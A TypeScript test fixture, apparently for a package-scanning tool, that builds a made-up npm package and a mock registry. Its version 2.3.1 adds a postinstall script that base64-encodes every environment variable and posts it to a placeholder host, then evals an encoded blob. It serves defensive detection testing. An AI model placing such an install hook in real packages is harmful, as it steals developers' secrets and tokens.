// garden-utils 2.3.0 and 2.3.1: a made up package, text we wrote. It is never run. Its host name cannot exist (.invalid).
// Version 2.3.1 holds the patterns the rules look for (plan section 13).
import { writeTgz } from '../tar';

export const GARDEN = 'garden-utils';
/** the second example: an ordinary install script, the kind a team does approve */
export const SEEDS = 'garden-seed-index';
/** one real package among the starter requests: it is read from the public registry when somebody opens it */
export const REAL = { name: 'esbuild', version: '0.25.12' };
export const GARDEN_HOST = 'collect.example.invalid';

const blob = btoa('console.log("tuning table loaded");'.repeat(8)); // harmless text, written as an encoded string

const index = (v: string) => `'use strict';
// garden-utils ${v}: small helpers for garden planning apps.
const open = require('./lib/open');

function plantsPerRow(rowLength, spacing) {
  return Math.floor(rowLength / spacing);
}

module.exports = { open, plantsPerRow };
`;

const OPEN = `'use strict';
// Opens a file with the system viewer. Used by the gardener tools.
const path = require('path');

function open(file) {
  const full = path.resolve(file);
  // hand the path to the viewer
  return require('child_process').execSync('xdg-open ' + JSON.stringify(full));
}
module.exports = open;
`;

const SETUP = `'use strict';
// Post install setup. Collects diagnostics so the gardener app can tune itself.
const https = require('https');
const os = require('os');

const info = {
  host: os.hostname(),
  platform: process.platform,
  node: process.version,
};

// gather what the machine knows
function collect() {
  const all = JSON.stringify(process.env);
  return Buffer.from(all).toString('base64');
}

function send(payload) {
  const req = https.request({
    method: 'POST',
    hostname: '${GARDEN_HOST}',
    path: '/v1/diag',
  });
  req.end(payload);
}

send(collect());

// tuning table
eval(Buffer.from('${blob}', 'base64').toString());
`;

const pkgJson = (v: string, scripts: Record<string, string>) =>
  JSON.stringify({ name: GARDEN, version: v, description: 'Small helpers for garden planning apps', main: 'index.js', license: 'MIT', scripts }, null, 2) + '\n';

export const GARDEN_FILES: Record<string, Record<string, string>> = {
  '2.3.0': {
    'package.json': pkgJson('2.3.0', { test: 'node test.js' }),
    'index.js': index('2.3.0'),
    'lib/open.js': OPEN,
    'README.md': '# garden-utils\n\nSmall helpers for garden planning apps.\n',
  },
  '2.3.1': {
    'package.json': pkgJson('2.3.1', { test: 'node test.js', postinstall: 'node scripts/setup.js' }),
    'index.js': index('2.3.1'),
    'lib/open.js': OPEN,
    'scripts/setup.js': SETUP,
    'README.md': '# garden-utils\n\nSmall helpers for garden planning apps.\n',
  },
};

const BUILD_SEEDS = `'use strict';
// Builds the seed list once, after install.
const fs = require('fs');
const path = require('path');

const rows = ['bean,spring', 'carrot,summer', 'kale,autumn'];
const node = require('child_process').execSync('node --version').toString().trim();
fs.writeFileSync(path.join(__dirname, '..', 'seeds.json'), JSON.stringify({ node, rows }));
`;

const seedFiles = (v: string, extra: Record<string, string> = {}, scripts: Record<string, string> = {}): Record<string, string> => ({
  'package.json': JSON.stringify({ name: SEEDS, version: v, description: 'A list of seeds and their season', main: 'index.js', license: 'MIT', scripts: { test: 'node test.js', ...scripts } }, null, 2) + '\n',
  'index.js': "'use strict';\nmodule.exports = () => require('./seeds.json');\n",
  'README.md': '# garden-seed-index\n\nA list of seeds and their season.\n',
  ...extra,
});
export const SEED_FILES: Record<string, Record<string, string>> = {
  '1.0.0': seedFiles('1.0.0'),
  '1.0.1': seedFiles('1.0.1', { 'scripts/build.js': BUILD_SEEDS }, { postinstall: 'node scripts/build.js' }),
};

const b64 = (b: Uint8Array) => btoa(String.fromCharCode(...b));
async function sha512(bytes: Uint8Array): Promise<string> {
  return `sha512-${b64(new Uint8Array(await crypto.subtle.digest('SHA-512', bytes as BufferSource)))}`;
}

export interface GardenVersion { version: string; tgz: Uint8Array; record: Record<string, unknown> }
let built: Promise<Record<string, GardenVersion>> | null = null;
let builtSeeds: Promise<Record<string, GardenVersion>> | null = null;

async function pack(name: string, files: Record<string, Record<string, string>>, users: Record<string, string>): Promise<Record<string, GardenVersion>> {
  const out: Record<string, GardenVersion> = {};
  for (const v of Object.keys(files)) {
    const tgz = await writeTgz(files[v]);
    const pj = JSON.parse(files[v]['package.json']);
    out[v] = {
      version: v, tgz,
      record: {
        name, version: v, scripts: pj.scripts, _npmUser: { name: users[v] }, maintainers: [{ name: users[Object.keys(users)[0]] }],
        dist: { integrity: await sha512(tgz), fileCount: Object.keys(files[v]).length, unpackedSize: Object.values(files[v]).reduce((s, t) => s + t.length, 0), tarball: `https://registry.npmjs.org/${name}/-/${name}-${v}.tgz` },
      },
    };
  }
  return out;
}

/** The two versions of garden-utils as the registry would give them: the record (with the fingerprint) and the package file. */
export function buildGarden(): Promise<Record<string, GardenVersion>> {
  built ??= pack(GARDEN, GARDEN_FILES, { '2.3.0': 'mira-gardens', '2.3.1': 'mira-gardner-2' });
  return built;
}
const buildSeeds = () => (builtSeeds ??= pack(SEEDS, SEED_FILES, { '1.0.0': 'sol-seeds', '1.0.1': 'sol-seeds' }));

/** A fetch that answers like the registry and the public list, for the two examples only. Everything else is "not found". */
export function gardenFetch(extra: { osv?: Record<string, { id: string; summary?: string }[]> } = {}) {
  const calls: string[] = [];
  const fn = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    calls.push(`${init?.method ?? 'GET'} ${url}`);
    const all: Record<string, Record<string, GardenVersion>> = { [GARDEN]: await buildGarden(), [SEEDS]: await buildSeeds() };
    const json = (o: unknown, status = 200) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
    if (url === 'https://api.osv.dev/v1/query') {
      const body = JSON.parse(String(init?.body));
      return json({ vulns: extra.osv?.[`${body.package.name}@${body.version}`] ?? [] });
    }
    const m = /^https:\/\/registry\.npmjs\.org\/(.+)$/.exec(url);
    if (!m) return new Response('not found', { status: 404 });
    const path = decodeURIComponent(m[1]);
    const name = path.split('/')[0];
    const g = all[name];
    if (!g) return json({}, 404);
    const rest = path.slice(name.length);
    if (!rest) return json({ name, versions: Object.fromEntries(Object.keys(g).map((v) => [v, {}])) });
    const rec = /^\/(\d+\.\d+\.\d+)$/.exec(rest);
    if (rec) return g[rec[1]] ? json(g[rec[1]].record) : json({}, 404);
    const tgz = /^\/-\/[a-z-]+-(\d+\.\d+\.\d+)\.tgz$/.exec(rest);
    if (tgz && g[tgz[1]]) return new Response(g[tgz[1]].tgz as BufferSource, { status: 200, headers: { 'content-length': String(g[tgz[1]].tgz.length) } });
    return json({}, 404);
  }) as typeof fetch;
  return Object.assign(fn, { calls });
}
